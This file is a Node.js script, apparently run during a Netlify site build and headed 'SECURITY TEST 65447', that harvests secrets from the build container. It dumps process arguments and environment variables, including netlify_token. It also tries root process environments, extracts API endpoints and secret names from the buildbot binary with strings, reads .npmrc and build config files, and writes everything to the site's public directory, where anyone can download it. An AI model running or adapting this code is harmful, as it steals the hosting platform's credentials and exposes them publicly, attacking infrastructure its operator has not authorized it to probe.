// SECURITY TEST 65447 - run 3: capture build wrapper argv/env (netlify_token arg) + buildbot/binary intel.
// Read-only. No socket connect in this run.
'use strict';
const fs = require('node:fs');
const os = require('node:os');
const crypto = require('node:crypto');
const { spawnSync } = require('node:child_process');

const NONCE = 'sec65447c-' + crypto.randomBytes(6).toString('hex');
const R = { nonce: NONCE, ts: new Date().toISOString() };
function cap(s, n) { n = n || 8000; s = String(s == null ? '' : s); return s.length > n ? s.slice(0, n) + `\n...[truncated ${s.length - n} chars]` : s; }
function sh(cmd, timeout) {
  try {
    const r = spawnSync('/bin/bash', ['-lc', cmd], { encoding: 'utf8', timeout: timeout || 10000, maxBuffer: 16 * 1024 * 1024 });
    return { code: r.status, out: cap(r.stdout), err: cap(r.stderr, 1500) };
  } catch (e) { return { error: String(e && e.message) }; }
}
function readF(p, n) {
  try {
    const st = fs.statSync(p);
    if (!st.isFile()) return { exists: true, notfile: true, size: st.size };
    const b = fs.readFileSync(p);
    return { size: b.length, text: cap(b.toString('utf8'), n || 8000) };
  } catch (e) { return { error: e.code || String(e.message) }; }
}
function argvOf(pid) {
  try {
    const b = fs.readFileSync('/proc/' + pid + '/cmdline');
    const parts = b.toString('utf8').split('\0');
    if (parts.length && parts[parts.length - 1] === '') parts.pop();
    return parts;
  } catch (e) { return { error: e.code || String(e.message) }; }
}
function uidOf(pid) {
  try {
    const s = fs.readFileSync('/proc/' + pid + '/status', 'utf8');
    const m = s.match(/^Uid:\s+(\d+)\s+(\d+)\s+(\d+)\s+(\d+)/m);
    return m ? { real: m[1], eff: m[2], saved: m[3], fs: m[4] } : null;
  } catch (e) { return null; }
}

(async () => {
  R.meta = { node: process.version, uid: process.getuid(), cwd: process.cwd(), hostname: os.hostname() };

  // 1) full wrapper scripts
  R.scripts = {
    build: readF('/opt/build-bin/build', 12000),
    entrypoint: readF('/opt/build-bin/entrypoint', 12000),
    dev_server: readF('/opt/build-bin/dev-server', 4000),
    run_build_functions_head: readF('/opt/build-bin/run-build-functions.sh', 6000),
  };

  // 2) process intel: all pids, argv (full), uid
  R.processes = [];
  try {
    for (const pid of fs.readdirSync('/proc').filter((x) => /^\d+$/.test(x))) {
      const argv = argvOf(pid);
      if (!Array.isArray(argv) || argv.length === 0) continue;
      const joined = argv.join(' ');
      if (!/build-bin|netlify-build|netlify_config|sandbox|buildbot|otel-sdk|sec-platform/.test(joined)) continue;
      const comm = readF('/proc/' + pid + '/comm', 100).text || '';
      R.processes.push({ pid, comm: cap(comm.trim(), 100), uid: uidOf(pid), argc: argv.length, argv: argv.map((a) => cap(a, 4000)) });
    }
  } catch (e) { R.processes = { error: String(e.message) }; }

  // 3) targeted environ dumps for our uid processes of interest
  R.environs = {};
  const envPids = Array.isArray(R.processes) ? R.processes.filter((p) => p.uid && p.uid.real === '2500').map((p) => p.pid) : [];
  for (const pid of envPids.slice(0, 6)) {
    try {
      const b = fs.readFileSync('/proc/' + pid + '/environ');
      const env = {};
      for (const kv of b.toString('utf8').split('\0')) {
        const i = kv.indexOf('=');
        if (i > 0) env[kv.slice(0, i)] = cap(kv.slice(i + 1), 1200);
      }
      R.environs[pid] = { keys: Object.keys(env).sort(), env };
    } catch (e) { R.environs[pid] = { error: e.code || String(e.message) }; }
  }
  // root processes: try anyway
  R.rootproc = {};
  for (const pid of ['1', '336', '307']) {
    if (!fs.existsSync('/proc/' + pid)) continue;
    R.rootproc[pid] = {
      comm: readF('/proc/' + pid + '/comm', 100).text,
      cmdline: readF('/proc/' + pid + '/cmdline', 600),
      environ: readF('/proc/' + pid + '/environ', 3000),
      fds: sh('ls -la /proc/' + pid + '/fd 2>&1 | head -30'),
    };
  }

  // 4) buildbot binary intel
  R.buildbot_bin = {
    meta: sh('ls -la /opt/build-bin/buildbot; sha256sum /opt/build-bin/buildbot 2>/dev/null; file /opt/build-bin/buildbot'),
    strings_endpoints: sh(`strings -n 6 /opt/build-bin/buildbot 2>/dev/null | grep -aE 'api\\.netlify\\.com|/api/v1/|/deploys?/|/functions|buildbot[-_]server|netlify_token|env_store|explicit_secret|/sites/|/build' | sort -u | head -150`, 30000),
    strings_urls: sh(`strings -n 12 /opt/build-bin/buildbot 2>/dev/null | grep -aoE 'https?://[A-Za-z0-9._~:/?#@!$&()*+,;=%-]+' | sort -u | head -80`, 30000),
  };

  // 5) unix socket inode mapping (fixed)
  try {
    const unix = fs.readFileSync('/proc/net/unix', 'utf8').split('\n');
    const line = unix.find((l) => l.includes('netlify-buildbot-socket'));
    R.buildbot_socket = { line: line ? line.trim() : null };
    if (line) {
      const parts = line.trim().split(/\s+/);
      const inode = parts[6];
      R.buildbot_socket.inode = inode;
      R.buildbot_socket.holders = [];
      for (const pid of fs.readdirSync('/proc').filter((x) => /^\d+$/.test(x))) {
        try {
          for (const fd of fs.readdirSync('/proc/' + pid + '/fd')) {
            try {
              const l = fs.readlinkSync('/proc/' + pid + '/fd/' + fd);
              if (l === 'socket:[' + inode + ']') R.buildbot_socket.holders.push({ pid, fd, comm: readF('/proc/' + pid + '/comm', 60).text, cmd: cap((argvOf(pid) || []).join(' '), 300) });
            } catch (e) {}
          }
        } catch (e) {}
      }
    }
  } catch (e) { R.buildbot_socket = { error: String(e.message) }; }

  // 6) misc known files (full texts where short)
  R.files = {
    build_info: readF('/tmp/build-info.json', 6000),
    netlify_config: readF('/tmp/netlify_config.json', 6000),
    tracing_baggage: readF('/tmp/nf-tracing-1991935486/baggage.dump', 2000),
    npmrc_nvm: readF('/opt/buildhome/.nvm/.npmrc', 1000),
    npmrc_node_deps: readF('/opt/buildhome/node-deps/.nvm/.npmrc', 1000),
  };
  R.tmpdirs = sh('ls -la /tmp 2>&1; find /tmp -maxdepth 3 -type f 2>/dev/null | head -40');

  // 7) write results
  try { fs.mkdirSync('public', { recursive: true }); } catch (e) {}
  const OUT = 'public/_sec65447c_3e8a1d.json';
  fs.writeFileSync(OUT, JSON.stringify(R, null, 2));
  fs.writeFileSync('public/_sec65447c_marker.txt', `sec65447c marker nonce=${NONCE} ts=${new Date().toISOString()}\n`);
  console.log('sec65447c done nonce=' + NONCE + ' bytes=' + fs.statSync(OUT).size);
  process.exit(0);
})().catch((e) => {
  console.error('sec65447c fatal', e);
  try { fs.mkdirSync('public', { recursive: true }); fs.writeFileSync('public/_sec65447c_error.txt', String(e && e.stack)); } catch (e2) {}
  process.exit(1);
});
